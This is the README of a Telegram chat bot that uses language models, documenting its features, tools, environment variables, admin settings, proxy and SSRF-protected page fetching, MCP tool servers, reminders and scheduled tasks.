# Telegram LLM Bot [![build status](https://ci.skobk.in/api/badges/skobkin/telegram-ollama-reply-bot/status.svg)](https://ci.skobk.in/skobkin/telegram-ollama-reply-bot) [![latest release](https://git.skobk.in/skobkin/telegram-ollama-reply-bot/badges/release.svg)](https://git.skobk.in/skobkin/telegram-ollama-reply-bot/releases)

![Project Banner](/docs/images/banner.webp)

## Functionality

- Context-dependent dialogue in chats
- Summarization of articles by provided link (SSRF-protected fetching, quality-scored extraction backends, Markdown output)
- Optional per-chat auto-summarizer mode: linked long-form articles in ordinary chat messages are summarized automatically
- Reactions to the bot's messages are recorded in conversation history and shown to the model as per-user feedback
- The model can react to a user's message with an emoji (`set_reaction` tool) instead of, or alongside, a text reply
- An administrator-curated sticker catalog: the model sends stickers by semantic ID, emoji or short English mood (`send_sticker`; `list_stickers` to browse); the catalog is built from regular Telegram sticker sets through an admin YAML export/import and persists in SQLite
- Optional image generation: the model can create a picture on an explicit request and send it to the chat (`generate_image`); the first backend is OpenAI-compatible (for example MiniMax `MiniMax-H3-Image`) and more can be added behind the same interface
- Optional live tool-execution previews while a reply is being generated (temporary message in groups, message draft in private chats), with a collapsible tool-history section appended to the final reply
- Image recognition and description
- Tool-assisted free-form chat with
  - URL retrieval
  - Optional external web search
  - History lookup
  - Summary lookup
  - Current-time lookup
  - Poll creation
  - Durable reminders
- Runtime model selection: global defaults and per-chat overrides for the generation, summarize, image-recognition, and System One decision models, managed from the admin UI (summarize and image recognition use the generation model until set)
- Opt-in interactive participation: when a chat's interaction profile enables it, a System One decision engine evaluates ordinary group messages that did not explicitly trigger the bot and reacts or replies when the profile finds them suitable (private chats are never evaluated proactively)
- `decision_choose` / `decision_assess` tools delegating small semantic decisions to the configured System One decision model
- Privacy-preserving, persistent aggregate statistics: System One interaction outcomes and tool usage (advertisement, calls, errors, recovery, latency per tool), kept in the SQLite database across restarts and exported from the admin UI as versioned JSON documents with PNG reports
- Named custom interaction profiles: copies of a built-in profile with their own actions and thresholds, created and edited in the web admin UI and assigned globally or per chat
- Optional web admin UI (off by default): settings review and save, prompts with diffs and a preview before saving, interaction profiles, browsing and editing of cataloged stickers, chats, access, a schedule page for reminders and scheduled tasks, status, audit log and statistics views in the browser (including LLM request latency, failures and token use by request kind and model), with Telegram sign-in
- Emergency alerts by direct message to the users in `BOT__ADMIN_IDS` (each has to press Start in the bot's private chat once): history daemon problems, a failing chat model or database, reminders Telegram refuses, a stopped reminder scheduler and rejected search keys (see [admin alerts](docs/specs/admin_alerts.md))
- Optional `historyd` daemon that keeps conversation history and image descriptions in RAM across bot restarts and updates (see [External history daemon](docs/external_history.md))
- Optional [Model Context Protocol](https://modelcontextprotocol.io) (MCP) servers that publish additional tools at startup (Streamable HTTP transport)

## Configuration

Deployment configuration — endpoints, credentials, budgets of memory and
storage, hard switches — comes from the following environment variables. The
settings an admin tunes while the bot runs (models, timeouts, limits, search
providers, the log level) live in the admin menu instead: see "Runtime
settings" below. At startup the bot warns, by name, about every set variable
under its prefixes that it does not read.

| Variable                                            | Description                                                                                                       | Required | Default                  |
|-----------------------------------------------------|-------------------------------------------------------------------------------------------------------------------|----------|--------------------------|
| `BOT__TELEGRAM__TOKEN`                              | Telegram Bot API token                                                                                            | Yes      | -                        |
| `BOT__TELEGRAM__READ_ALL_GROUP_MESSAGES`            | When `true`, turns the bot's Telegram privacy mode off at startup, so it receives all group messages. `false` leaves the setting as it is; it does not turn privacy mode back on.| No       | `false`                  |
| `LLM__BACKENDS__OPENAI_COMPAT__BASE_URL`            | Base URL for OpenAI-compatible backend                                                                            | No       | empty                    |
| `LLM__BACKENDS__OPENAI_COMPAT__API_TOKEN`           | API token for OpenAI-compatible backend                                                                           | No       | empty                    |
| `LLM__IMAGE_RECOGNITION__MAX_IMAGE_BYTES`           | Client-side bound on downloaded image size in bytes (this bot's own choice; see the back-ends section).            | No       | `10485760`               |
| `LLM__IMAGE_RECOGNITION__MINIMAX_VLM__BASE_URL`     | MiniMax VLM endpoint base URL (`https://api.minimax.io` global, `https://api.minimaxi.com` China; must match key). | No       | `https://api.minimax.io` |
| `LLM__IMAGE_RECOGNITION__MINIMAX_VLM__API_KEY`      | MiniMax API key. Without it the MiniMax recognizer cannot be selected in the admin menu; never inherited from the OpenAI-compatible token. | No | - |
| `LLM__IMAGE_RECOGNITION__MINIMAX_VLM__TIMEOUT`      | Per-request timeout for MiniMax VLM calls. Accepts Go duration strings.                                            | No       | `60s`                    |
| `LLM__IMAGE_RECOGNITION__OPENAI_COMPAT__BASE_URL`   | Optional dedicated OpenAI-compatible endpoint for image recognition. Empty reuses the conversational backend.      | No       | empty                    |
| `LLM__IMAGE_RECOGNITION__OPENAI_COMPAT__API_TOKEN`  | Token for the dedicated image endpoint. Only valid together with its `BASE_URL`.                                  | No       | empty                    |
| `STATE__MAX_BYTES`                                  | Soft total in-memory state budget in bytes. Ignored with `STATE__BACKEND=remote` (set it on the daemon). | No       | `268435456`              |
| `STATE__HISTORY_MAX_BYTES`                          | Soft history bucket budget in bytes. Ignored with `STATE__BACKEND=remote` (set it on the daemon). | No       | `167772160`              |
| `STATE__HISTORY_STREAMS_MAX`                        | Maximum number of active conversation scopes kept in RAM. Ignored with `STATE__BACKEND=remote` (set it on the daemon). | No       | `1024`                   |
| `STATE__IMAGE_CACHE_MAX_BYTES`                      | Maximum image-description cache size in bytes. Ignored with `STATE__BACKEND=remote` (set it on the daemon). | No       | `67108864`               |
| `STATE__IMAGE_CACHE_TTL`                            | TTL for cached image descriptions. Accepts Go duration strings (e.g. `1h`, `24h`). Ignored with `STATE__BACKEND=remote` (set it on the daemon). | No       | `24h`                    |
| `STATE__BACKEND`                                    | Where history and the image cache live: `memory` or `remote` (the [`historyd` daemon](docs/external_history.md)). With `remote` the bot pauses while the daemon cannot be reached and sends outage alerts to `BOT__ADMIN_IDS`; at startup it starts paused only when the daemon cannot be reached, and exits on a rejection or any other non-transient `Hello` error. | No | `memory` |
| `STATE__REMOTE__URL`                                | Daemon base URL (`http` or `https`, no credentials in it)                                                         | With `remote` | -                   |
| `STATE__REMOTE__AUTH_TOKEN`                         | Bearer token, equal to the daemon's `HISTORYD__AUTH_TOKEN`                                                        | With `remote` | -                   |
| `STATE__REMOTE__TIMEOUT`                            | Time budget of one daemon operation, retries included. Accepts Go duration strings.                               | No       | `5s`                     |
| `CONTENT__FETCH__DENY_DOMAINS`                      | Comma-separated domains (with subdomains, IDN supported) blocked in addition to the built-in SSRF policy.          | No       | empty                    |
| `CONTENT__FETCH__DENY_CIDRS`                        | Comma-separated IPv4/IPv6 addresses or CIDR ranges blocked in addition to the built-in SSRF policy.               | No       | empty                    |
| `CONTENT__FETCH__PROXY_DNS_CHECK`                   | Behind `HTTP_PROXY`/`HTTPS_PROXY`, look a page's host up locally first and refuse private or denied addresses. See [Fetching pages through a proxy](#fetching-pages-through-a-proxy). | No | `true` |
| `PROVIDERS__TAVILY__API_KEY`                        | Tavily provider API key                                                                                           | No       | empty                    |
| `PROVIDERS__KAGI__API_KEY`                          | Kagi provider API key                                                                                             | No       | empty                    |
| `SYSTEMONE__BASE_URL`                               | System One decision backend base URL, e.g. `http://llama-swap:8080/v1` (Jev protocol, `POST /v1/systemone`; llama.cpp ≥ b11361 or llama-swap ≥ v262). A URL with a path is used as given, like the LLM backend URL; `/v1` is added only to a bare server address. Empty means the main LLM backend (URL and token) serves decisions. Either way proactive participation and the decision tools stay off until a decision model is selected in the admin UI. | No | empty |
| `SYSTEMONE__API_KEY`                                | Optional bearer token for the decision backend (llama-swap deployments typically require it). Only valid together with `BASE_URL`. | No | empty |
| `SYSTEMONE__MAX_RESPONSE_BYTES`                     | Maximum decision response body size the client is willing to read.                                                 | No       | `4194304`                |
| `IMAGE_GENERATION__BACKEND`                         | Image generation backend: `openai_compat`, or empty to disable the feature (no tool, no admin settings). See "Image generation". | No | empty |
| `IMAGE_GENERATION__OPENAI_COMPAT__BASE_URL`         | OpenAI-style base URL **including the version segment** (MiniMax: `https://api.minimax.io/v1`); `/images/generations` is appended. Leave it and the token both empty to use the main LLM backend. | Cond. | empty |
| `IMAGE_GENERATION__OPENAI_COMPAT__API_TOKEN`        | Bearer token for the generation endpoint. Required with its `BASE_URL`; scrubbed from logs and errors.            | Cond.    | empty                    |
| `IMAGE_GENERATION__OPENAI_COMPAT__OMIT_RESPONSE_FORMAT` | Do not send `response_format` (required for OpenAI gpt-image models). | No | `false` |
| `IMAGE_GENERATION__MAX_IMAGE_BYTES`                 | Largest accepted generated image (decimal bytes; Telegram photos are limited to 10 MB).                            | No       | `10000000`               |
| `SENTRY__DSN`                                       | Sentry DSN for error tracking                                                                                     | No       | empty                    |
| `HTTP__LISTEN_ADDR`                                 | Address of the bot's HTTP listener, e.g. `:8080` or `0.0.0.0:8080`. It serves `GET /healthz` and, with `WEB__ENABLED`, the web admin UI. Empty means no listener. See "Health check". | No | empty |
| `WEB__ENABLED`                                      | Serve the web admin UI on the HTTP listener. Needs `HTTP__LISTEN_ADDR`, `WEB__PUBLIC_URL` and `WEB__OIDC__CLIENT_SECRET`; the bot refuses to start without them. | No | `false` |
| `WEB__PUBLIC_URL`                                   | Origin the admin's browser opens the UI at, e.g. `https://bot.example.com`: `https://`, no path (the UI is served at the root of its own host name). `http://localhost` and `http://127.0.0.1` are accepted for local testing. Required with `WEB__ENABLED`. | Cond. | empty |
| `WEB__OIDC__CLIENT_SECRET`                          | Client Secret of the bot's Telegram Login (OpenID Connect) setup, used to sign admins in to the web UI. Required with `WEB__ENABLED`; scrubbed from logs and errors. | Cond. | empty |
| `WEB__TRUSTED_PROXIES`                              | Comma-separated IPv4/IPv6 addresses or CIDR ranges of the reverse proxies in front of the UI (a bare address means that one host), e.g. `10.0.0.2,172.18.0.0/24`. For connections from these, the failed sign-in limit is keyed by the client address in `X-Forwarded-For` instead of the proxy's. List only proxies: a host inside a listed range can choose its own limit key, so the listener must be reachable only through the proxy. Empty means no proxy is trusted. See "Behind a reverse proxy". | No | empty |
| `PERSISTENT__STORE_PATH`                            | Path to the SQLite database used for durable bot data                                                             | No       | `/data/db.sqlite`        |
| `BOT__ADMIN_IDS`                                    | Comma-separated list of admin user IDs                                                                            | No       | empty                    |
| `BOT__DM_ADMINS_ONLY`                               | When `true`, private-chat messages from non-admin users are silently dropped before any processing (history, catalog, stats, commands, LLM). Group chats are unaffected. With an empty `BOT__ADMIN_IDS` this drops **all** private messages. | No       | `false`                  |
| `MCP__ENABLED`                                     | Master switch for MCP tool servers; tools are registered only when `true`                                         | No       | `false`                  |
| `MCP__SERVERS__<NAME>__URL`                        | Streamable HTTP endpoint of an MCP server (e.g. `https://mcp.example.com/mcp`)                                    | No       | empty                    |
| `MCP__SERVERS__<NAME>__HEADERS__<SEG>[__<SEG>...]` | HTTP header sent to that MCP server (e.g. `Authorization=Bearer …`). Values are never logged.                     | No       | empty                    |
| `MCP__SERVERS__<NAME>__INSECURE`                   | Allow plain `http://` for this server. Required for local development.                                            | No       | `false`                  |
| `MCP__SERVERS__<NAME>__TIMEOUT`                    | Per-tool-call timeout. Go duration string (e.g. `30s`); caps tool calls, not the standing connection.             | No       | `15s`                    |
| `MCP__SERVERS__<NAME>__INVOCATION_POLICY`          | Default invocation policy for this server: `discretionary`, `discretionary_paid`, or `explicit_request_only`      | No       | derived from `readOnlyHint` |
| `MCP__SERVERS__<NAME>__SIDE_EFFECTING`             | Force `true`/`false` for the side-effecting flag of every tool from this server                                   | No       | derived from `readOnlyHint` |
| `MCP__SERVERS__<NAME>__RESULT_CHAR_BUDGET`         | Maximum characters of a tool result forwarded to the model. Must be at least 512 when set.                  | No       | `3500`                   |
| `MCP__SERVERS__<NAME>__ALLOWED_TOOLS`              | Comma-separated whitelist of tool names to expose from this server. Misnamed entries fail at startup.             | No       | empty                    |
| `MCP__SERVERS__<NAME>__RESTRICTED_TOOLS`           | Comma-separated deny-list of tool names to drop from this server. Misnamed entries fail at startup.               | No       | empty                    |
| `MCP__SERVERS__<NAME>__OPTIONAL`                   | When `true`, a connection failure on startup is logged and skipped instead of aborting the bot                    | No       | `false`                  |

### Runtime settings

These settings are stored in the SQLite database and changed in the admin menu
(🌍 Global settings) without a restart; each one shows its help text, range and
default there. On the first start of 0.35.0 the bot imports the value of the
former environment variable once (see UPGRADE.md); after that the variable is
no longer read.

| Setting (menu section ▸ label)                    | Former variable                                   | Default                  |
|---------------------------------------------------|---------------------------------------------------|--------------------------|
| 🤖 Models ▸ Generation model                      | `LLM__FEATURES__CHAT__MODEL`                      | none (the bot cannot reply until one is selected) |
| 🤖 Models ▸ Summarize model                       | `LLM__FEATURES__SUMMARIZE__MODEL`                 | the generation model     |
| 🤖 Models ▸ Image recognition model               | `LLM__FEATURES__IMAGE_RECOGNITION__MODEL`         | the generation model     |
| 🧠 Interactivity ▸ Decision history               | — (new)                                           | `10` messages            |
| 🧠 Interactivity ▸ Decision timeout               | `SYSTEMONE__TIMEOUT`                              | `60s`                    |
| 🧠 Interactivity ▸ Decision request size          | `SYSTEMONE__INPUT_BUDGET_BYTES`                   | `96 KiB`                 |
| 💬 Replies & history ▸ Processing timeout         | `BOT__PROCESSING_TIMEOUT`                         | `30s`                    |
| 💬 Replies & history ▸ History window             | `LLM__UNCOMPRESSED_HISTORY_LIMIT`                 | `15` messages            |
| 💬 Replies & history ▸ Summarize after            | `LLM__HISTORY_SUMMARY_THRESHOLD`                  | `5` messages             |
| 📰 Link summaries ▸ Minimum article length        | `BOT__AUTO_SUMMARY__MIN_TEXT_LENGTH`              | `2000` characters        |
| 📰 Link summaries ▸ Repost cooldown               | `BOT__AUTO_SUMMARY__URL_COOLDOWN`                 | `12h`                    |
| 📰 Link summaries ▸ Links per message             | `BOT__AUTO_SUMMARY__MAX_LINKS_PER_MESSAGE`        | `3`                      |
| 🛠 Tools ▸ ⚙ General ▸ Tool-call rounds           | `LLM__TOOL_LOOP_MAX_ITERATIONS`                   | `6`                      |
| 🛠 Tools ▸ ⚙ General ▸ Sticker cooldown           | — (new; was a fixed 30 s)                         | `30s`                    |
| 🛠 Tools ▸ 🔍 Web ▸ Search providers              | `SEARCH__BACKEND`, `SEARCH__CHAIN`                | from the former variables; empty turns web search off |
| 🛠 Tools ▸ 🔍 Web ▸ Extractors                    | `CONTENT__EXTRACT__BACKENDS`                      | `readability, trafilatura, domdistiller` |
| 🛠 Tools ▸ 🔍 Web ▸ Fetch timeout                 | `CONTENT__FETCH__TIMEOUT`                         | `10s`                    |
| 🛠 Tools ▸ 🔍 Web ▸ Fetch size limit              | `CONTENT__FETCH__MAX_BODY_BYTES`                  | `2 MiB`                  |
| 🛠 Tools ▸ 🔍 Web ▸ Fetch redirects               | `CONTENT__FETCH__MAX_REDIRECTS`                   | `5`                      |
| 🛠 Tools ▸ 🔍 Web ▸ Fetch user agent              | `CONTENT__FETCH__USER_AGENT`                      | Firefox-like desktop UA  |
| 🛠 Tools ▸ 🖼 Images ▸ Image recognition          | `LLM__IMAGE_RECOGNITION_ENABLED` (now also per chat) | on                    |
| 🛠 Tools ▸ 🖼 Images ▸ Image recognizer           | `LLM__IMAGE_RECOGNITION__RECOGNIZER`              | OpenAI-compatible        |
| 🛠 Tools ▸ 🖼 Images ▸ Generation cooldown        | `IMAGE_GENERATION__CHAT_COOLDOWN`                 | `1m`                     |
| 🛠 Tools ▸ 🖼 Images ▸ Generation timeout         | `IMAGE_GENERATION__TIMEOUT`                       | `1m`                     |
| 🛠 Tools ▸ 🖼 Images ▸ Parallel generations       | `IMAGE_GENERATION__MAX_CONCURRENT`                | `2`                      |
| 🛠 Tools ▸ 🕛 Scheduled tasks ▸ Scheduled tasks   | — (new; also per chat)                            | off                      |
| 🛠 Tools ▸ 🕛 Scheduled tasks ▸ Tasks per chat     | — (new)                                           | `5`                      |
| 🛠 Tools ▸ 🕛 Scheduled tasks ▸ Pause after failures | — (new)                                         | `3` failed runs (`0` never) |
| 🛠 Tools ▸ 🕛 Scheduled tasks ▸ Scheduled task timeout | — (new)                                       | same as the processing timeout |
| ⚙ System ▸ Log level                              | `LOG__LEVEL`                                      | `info`                   |
| ⚙ System ▸ Audit log retention                    | — (new)                                           | `180` days (`0` keeps everything) |

Search providers can only be selected while their API key is set
(`PROVIDERS__TAVILY__API_KEY`, `PROVIDERS__KAGI__API_KEY`); MiniMax image
recognition likewise needs `LLM__IMAGE_RECOGNITION__MINIMAX_VLM__API_KEY`. If a
selected provider or recognizer loses its key, it is skipped (search) or image
recognition turns off with a startup warning (MiniMax); the menu says why. A key
that the provider rejects at startup (refused, or no credits left) is handled
the same way: the provider or recognizer is skipped with a warning until the
key is fixed and the bot restarts, instead of stopping the boot.

### Network routing and the System One endpoint

All outbound connections — the Telegram Bot API, the LLM backend, article fetches, and the
System One decision endpoint — share the standard `HTTP_PROXY` / `HTTPS_PROXY` / `NO_PROXY`
environment policy; there is deliberately no System One–specific proxy configuration. To keep
local System One traffic local, add its host to `NO_PROXY` (loopback targets are always
direct). The startup `network routing snapshot` log line reports the effective proxy policy
per endpoint, with the System One URL credential-redacted.

### Fetching pages through a proxy

Web pages and feeds never come from private or local addresses, or from anything in `CONTENT__FETCH__DENY_CIDRS`.
Behind a proxy it is the proxy that connects, so the bot looks the host up itself before it hands over the request, and
refuses it when any answer is a denied address. Redirects are checked the same way.

Set `CONTENT__FETCH__PROXY_DNS_CHECK=false` when

- only the proxy has working DNS: a failed lookup allows the request, but waiting for it can cost about two seconds per
  page;
- the local DNS returns placeholder addresses for public sites, such as `198.18.0.0/15` in "fake IP" setups: every
  proxied fetch would be refused.

The check is not a hard guarantee, because the proxy resolves the name again and can get another answer. To be sure,
block private ranges on the proxy itself.

### Telegram connection recovery

A proxy can stop forwarding data without closing the connection. To recover from that, every
update poll has a 30-second client-side deadline, and the Telegram HTTP/2 connection is
health-checked with pings, which drops a silent one in about 25 seconds. Neither limits the
other connections, and there is nothing to configure.

An outage shows up in the log once, and so does its end:

- `telegram connection is dead, reconnecting` — `reason` is `http2_ping_timeout`, `poll_timeout`
  or `transport_error`.
- `telegram polling is failing, retrying` — Telegram answered with an error (`error_code` when
  it sent one).
- `telegram polling recovered` — with `outage_duration`, `consecutive_failures` and
  `backlog_updates`, the number of waiting updates the first successful poll brought.

During an outage, each retry also logs the underlying error from the Telegram library. Once the
network is back, polling can take about 40 seconds to resume.

Telegram keeps updates the bot has not received for up to 24 hours, so messages sent during a
shorter outage are delivered after recovery. If polling stops altogether while the bot is
running, the process exits with an error so that the container runtime can restart it.

### Prompt and persona management

Prompt templates, response language, character name, interactivity mode, whitelist rules, and per-chat
overrides are now stored in SQLite and managed from Telegram admin DMs.

Stored prompt templates use Go's [`text/template`](https://pkg.go.dev/text/template) placeholders:

- `chat` – `{{.Model}}`, `{{.Language}}`, `{{.Gender}}`, `{{.CharacterName}}`, `{{.Context}}`, `{{.ToolPolicy}}`, `{{.BotUsername}}` (the bot's own Telegram handle without the leading `@`; empty when unknown, so guard with `{{if .BotUsername}}`)
- `summarize` – `{{.Language}}`, `{{.MaxLength}}`
- `image_recognition` – `{{.Language}}`

`{{.Context}}` holds the hints that are stable for the chat: chat type, title and description, the topic note and the group reply rule. What changes from turn to turn (the trigger, the requester's profile and the reaction-only and scheduled task notes) is not part of it: the bot puts it in front of the last user message, so the system prompt stays the same and the backend can reuse its prompt cache.

Global fields: `character_name`, `language`, `gender`, `default_interactivity_mode`, `default_auto_summary_enabled`, `show_reply_previews`, `default_preview_mode`, `keep_tool_history`, `web_search_enabled`, `url_fetch_policy`, `image_generation_enabled`, `chat_model`, `summarize_model`, `image_recognition_model`, `image_generation_model`, `systemone_model`, `default_interaction_profile`, `decision_instructions`.
Per-chat fields: `character_name`, `language`, `gender`, `interactivity_mode`, `auto_summary_enabled`, `preview_mode`, `keep_tool_history`, `web_search_enabled`, `url_fetch_policy`, `image_generation_enabled`, `chat_model`, `systemone_model`, `interaction_profile`, `decision_instructions`.

## Usage

The bot supports the following commands:

| Command            | Description                               | Example                                                                                  |
|--------------------|-------------------------------------------|------------------------------------------------------------------------------------------|
| `/start`           | Start the bot and get a welcome message   | `/start`                                                                                 |
| `/help`            | Show help message with available commands | `/help`                                                                                  |
| `/summarize`, `/s` | Summarize text from the provided link     | `/summarize https://ex.co/article`, `/s https://ex.co/article concentrate on tech stuff` |
| `/stats`           | Show bot statistics (admin only)          | `/stats`                                                                                 |
| `/reset`           | Reset current chat history (admin only)   | `/reset`                                                                                 |
| `/admin`           | Open the interactive admin panel          | `/admin` (admin DMs only)                                                                |

You can also interact with the bot by:
- Mentioning it in a message
- Replying to its messages (interactivity mode `mentions_or_replies`)
- Sending direct messages in private chat when interactivity is enabled for that chat
- Sending images (the bot will describe what it sees in the image)

Conversation requests automatically include a compact timestamp/timezone and retained-history metadata block in front of the last user message, independent of custom persona templates. Retained history is RAM-only and is not complete Telegram history.

Ordinary chat replies always use the tool-capable chat workflow. The generation model selected in the admin menu (🤖 Models) must be one the backend serves with OpenAI-compatible tool calls; until one is selected, the bot answers mentions with a hint to select it and stays silent otherwise. The current tool set is:

- `search_web` for explicit internet lookups when at least one search provider is selected in the admin menu and web search is permitted for the chat (see "Web search permission")
- `get_current_time` for time-sensitive reasoning and schedule anchoring
- `datetime_math` for exact datetime diff, shift, weekday, and timezone conversion
- `datetime_format` for compact user-facing timestamp formatting
- `fetch_url_content` for opening links that matter to the conversation and reading search results, within the chat's URL fetch policy (see "URL fetch policy"; returns the article as Markdown when structure is available)
- `read_feed` for reading an RSS, Atom or JSON feed: items newest first (title, link, publication time, a short plain-text summary), optionally only those after an RFC3339 `since`, up to 30 per call (default 10); within the chat's URL fetch policy
- `find_feeds` for finding the feeds a web page advertises (`<link rel="alternate">`), or, when it advertises none, the first feed found at `/feed`, `/rss.xml`, `/atom.xml`, `/feed.xml` or `/index.xml` of the same site; also within the URL fetch policy
- `list_recent_links` for finding the exact URL of a link mentioned earlier in the current chat/topic history; only `http://` and `https://` links with a host are listed, so scheme-only or opaque forms such as `http:foo` or `https:/x` are skipped (they cannot be fetched anyway)
- `list_recent_images` for identifying recent image-bearing messages by `message_id` in the current chat/topic (while image recognition is enabled)
- `analyze_image` for re-analyzing one of those images under the model's own focused prompt (while image recognition is enabled; each call is a paid recognition request)
- `search_history` for indexed keyword and fuzzy full in-memory history lookup in the current chat/topic
- `get_message_thread_context` for compact reply-chain reconstruction when an older replied-to message has scrolled out of the recent verbatim context
- `get_message_context` for a retained message with nearest-first neighbours before and after it (retained history only)
- `calculate` for exact local arithmetic (float64; `^` is right-associative and binds tighter than unary minus)
- `convert_units` for local unit conversion across length, mass, volume, temperature, speed, pressure, energy and data sizes (decimal `kB` vs binary `KiB`; no currencies)
- `random_choice` for real random picks without replacement from a supplied list (zero-based indexes)
- `generate_chart` for locally rendered PNG line, bar (vertical/horizontal/stacked) and pie charts sent to the chat
- `generate_image` for an explicitly requested generated picture sent to the chat, when `IMAGE_GENERATION__BACKEND` is configured, a generation model is selected and image generation is permitted for the chat (see "Image generation"); one billed attempt per turn, spaced per chat
- `list_stickers` and `send_sticker` for browsing the curated sticker catalog and sending one sticker by semantic ID, emoji or short English mood; an unclear request returns candidates and sends nothing (at most one send attempt per turn; unprompted sends are additionally spaced 30 seconds per chat)
- `send_poll` for explicit vote/poll requests
- `send_quiz` for explicit quiz and trivia requests
- `send_dice` for explicit dice-roll and mini-game requests
- `list_chat_schedule`, `add_schedule_item`, `update_schedule_item`, `remove_schedule_item` for durable chat reminders
- `add_scheduled_task` for scheduled model runs (a stored prompt run on a schedule), offered only in chats where scheduled tasks are enabled (off by default; see "Scheduled tasks" below); `list_chat_schedule`, `update_schedule_item` (schedule only for a task) and `remove_schedule_item` cover both reminders and tasks

### Sticker catalog

Stickers are curated by an administrator; the model never sees raw Telegram file identifiers and cannot edit the
catalog. In the admin DM open **Stickers**, press **Export YAML…** and send a sticker set name or a
`t.me/addstickers/<name>` link: the bot replies with a YAML template (regular sticker sets only — mask and custom emoji
sets are rejected). Fill in an English `id` (for example `kitsu_happy`), a `description` and optional `tags` (any language) for
the stickers you want available, then press **Import YAML** and reply with the edited file. With the web admin UI on,
single stickers can also be browsed and edited there.

- **Export ZIP…** (or **Export ZIP** on a set card) sends the same template together with the actual sticker files as
  `stickers/<file_unique_id>.webp|.tgs|.webm`, so an image-capable LLM can fill in the YAML without guessing which picture
  is which. It is read-only and all-or-nothing (a failed download sends no archive); import still takes the edited YAML only.
- A sticker is selectable once it has both an `id` and a `description`; the rest of the set can stay blank and be annotated later.
- Exporting a set again prefills every saved annotation by the sticker's Telegram identity (order does not matter) and
  leaves only newly added stickers blank. Stickers Telegram no longer reports are listed under `missing` and keep their annotations.
- A blank field keeps the saved value; `enabled: false` hides one sticker; `reset: true` clears one sticker's annotations
  (it overrides the other fields of that entry); `forget: true` under `missing` deletes a retained entry for good.
- An import is validated as a whole and applied atomically; a stale template is rejected with advice to export again.
- The catalog lives in the SQLite database (schema migration 14 is applied automatically). A corrupt persisted catalog
  stops the bot from starting instead of exposing a partial one.

### External MCP tools

The bot can also expose tools published by external [Model Context Protocol](https://modelcontextprotocol.io) (MCP)
servers over Streamable HTTP. Each configured server is connected at startup, its `tools/list` is fetched, and
each remote tool is registered under the namespaced name `mcp_<server>__<tool>` (lowercased and `[a-z0-9_]`-normalized).
The LLM sees MCP tools alongside the built-ins; tool calls are routed back to the originating server.

MCP is disabled by default: tools are registered only when `MCP__ENABLED=true`. When the flag is `false` but servers
are still configured, the bot logs a warning at startup and runs without MCP tools. While disabled, per-server
validation is skipped, so a forgotten enable flag cannot block boot.

Header values are never written to logs. Header names are given as path segments after `HEADERS` and joined with `-`:
`MCP__SERVERS__BROWSER__HEADERS__X__API__KEY=v` sends the header `X-Api-Key`. A single segment keeps its literal
underscores, so `MCP__SERVERS__BROWSER__HEADERS__X_API_KEY=v` sends `X_Api_Key`.

A worked example: a hosted browser/search MCP server with bearer-token auth, only exposing two specific tools:

```env
MCP__ENABLED=true
MCP__SERVERS__BROWSER__URL=https://mcp.example.com/mcp
MCP__SERVERS__BROWSER__HEADERS__AUTHORIZATION=Bearer secret-token
MCP__SERVERS__BROWSER__TIMEOUT=120s
MCP__SERVERS__BROWSER__ALLOWED_TOOLS=fetch_url,summarize_page
```

A local development server (plain HTTP, fail-soft):

```env
MCP__ENABLED=true
MCP__SERVERS__LOCAL__URL=http://localhost:8765/mcp
MCP__SERVERS__LOCAL__INSECURE=true
MCP__SERVERS__LOCAL__OPTIONAL=true
```

Startup behaviour:

- If a server's `URL` is unreachable, the bot fails to start unless `OPTIONAL=true` is set for that server.
- Entries in `ALLOWED_TOOLS` or `RESTRICTED_TOOLS` that the server does not advertise are a hard startup error
  for non-optional servers (catches typos early).
- `TIMEOUT` caps each individual tool call (default `15s`, no upper limit; slow tools such as browser automation
  can use `120s` or more). It does not cap the standing connection to the server.
- `RESULT_CHAR_BUDGET` caps the final serialized JSON characters forwarded to the model (default `3500`, minimum `512`). Results are reduced structurally with explicit truncation metadata; identifiers and actionable errors are retained.
  It must be a positive integer when set; values `<= 0` are a startup configuration error.
- Tool invocation policy defaults to `discretionary` when the server's tool annotation sets `readOnlyHint=true`,
  and `explicit_request_only` otherwise. `discretionary_paid` is accepted and presented to the model exactly like
  `discretionary`: no cost warning is added. Use `explicit_request_only` to hold a costly tool back.
  Tools are considered side-effecting unless `readOnlyHint=true` or the operator overrides the flag.
  A non-destructive tool may still modify state.
- `INSECURE=true` is required to use a `http://` URL. HTTPS is the default and is enforced per server.

Reminder behavior in the first implementation slice:

- one-shot reminders use an exact RFC3339 timestamp internally
- recurring reminders support `interval_days`, `interval_weeks`, weekday rules, and monthly rules
- calendar-based reminders require an IANA timezone such as `Europe/Moscow`
- reminders survive restarts and are delivered back into the original chat topic when `topic_id` is present
- after downtime, recurring reminders emit only the latest missed occurrence and then continue on schedule
- a reminder can be updated (its text and/or schedule) or removed by its creator or a bot admin, only from the chat it
  belongs to and only when asked directly: proactive replies cannot update or remove reminders
- changing a schedule takes the full new schedule, including `schedule_type`; an update is a single write, so a
  rejected or failed change leaves the reminder as it was, and the topic stays as stored
- an update or removal that lands while the reminder is being delivered is not overwritten by that delivery
- a reminder has a state: `active`, `paused` or `done` (removed or completed). A paused reminder is kept across
  restarts but never delivered or advanced; resuming moves a recurring one to its next future occurrence (missed
  occurrences are not delivered) and delivers an overdue one-shot at once. `list_chat_schedule` reports the state, and a
  paused reminder can still be updated (it stays paused) or removed
- messages sent anonymously or on behalf of a channel identify no user, so they can neither create, update nor remove
  reminders
- a delivered reminder starts with `🔔 ` (it used to start with `Reminder: `)

### Scheduled tasks

A scheduled task is a stored prompt that the bot runs as a full model turn when it is due, in the chat and topic where it
was created, with the retained history, the persona and the usual tools, and posts the result with a `🕛 ` prefix (or
stays silent through `say_nothing`). Examples: a morning digest, a daily chat summary, "anything new on X?". Tasks are
off by default; turn them on in the admin menu (Tools ▸ Scheduled tasks) or the web settings, globally or per chat.

- the model creates a task with `add_scheduled_task` (title, self-contained prompt, the schedule fields of
  `add_schedule_item`) when asked explicitly; the creator or a bot admin removes it; a chat may hold
  `scheduled_tasks_max_per_chat` tasks (active and paused ones count)
- a run cannot change schedules, has no requester identity (an admin's task never runs with admin authority) and is
  bounded by `scheduled_task_timeout`
- a failed run posts `🕛 Scheduled task "…" failed.` with a Retry button (creator or admin); after
  `scheduled_tasks_pause_after_failures` failures in a row the task is paused
- administrators see counters and outcomes, can run a task now and remove or pause it on the web schedule page
- details, limits and the persistence statement for stored prompts: `docs/specs/scheduled_tasks.md`

`/summarize` still uses the direct extractor-plus-summary workflow and does not depend on the tool loop.

If no search provider is selected (🛠 Tools ▸ 🔍 Web ▸ Search providers), the `search_web` tool is not exposed to the model.

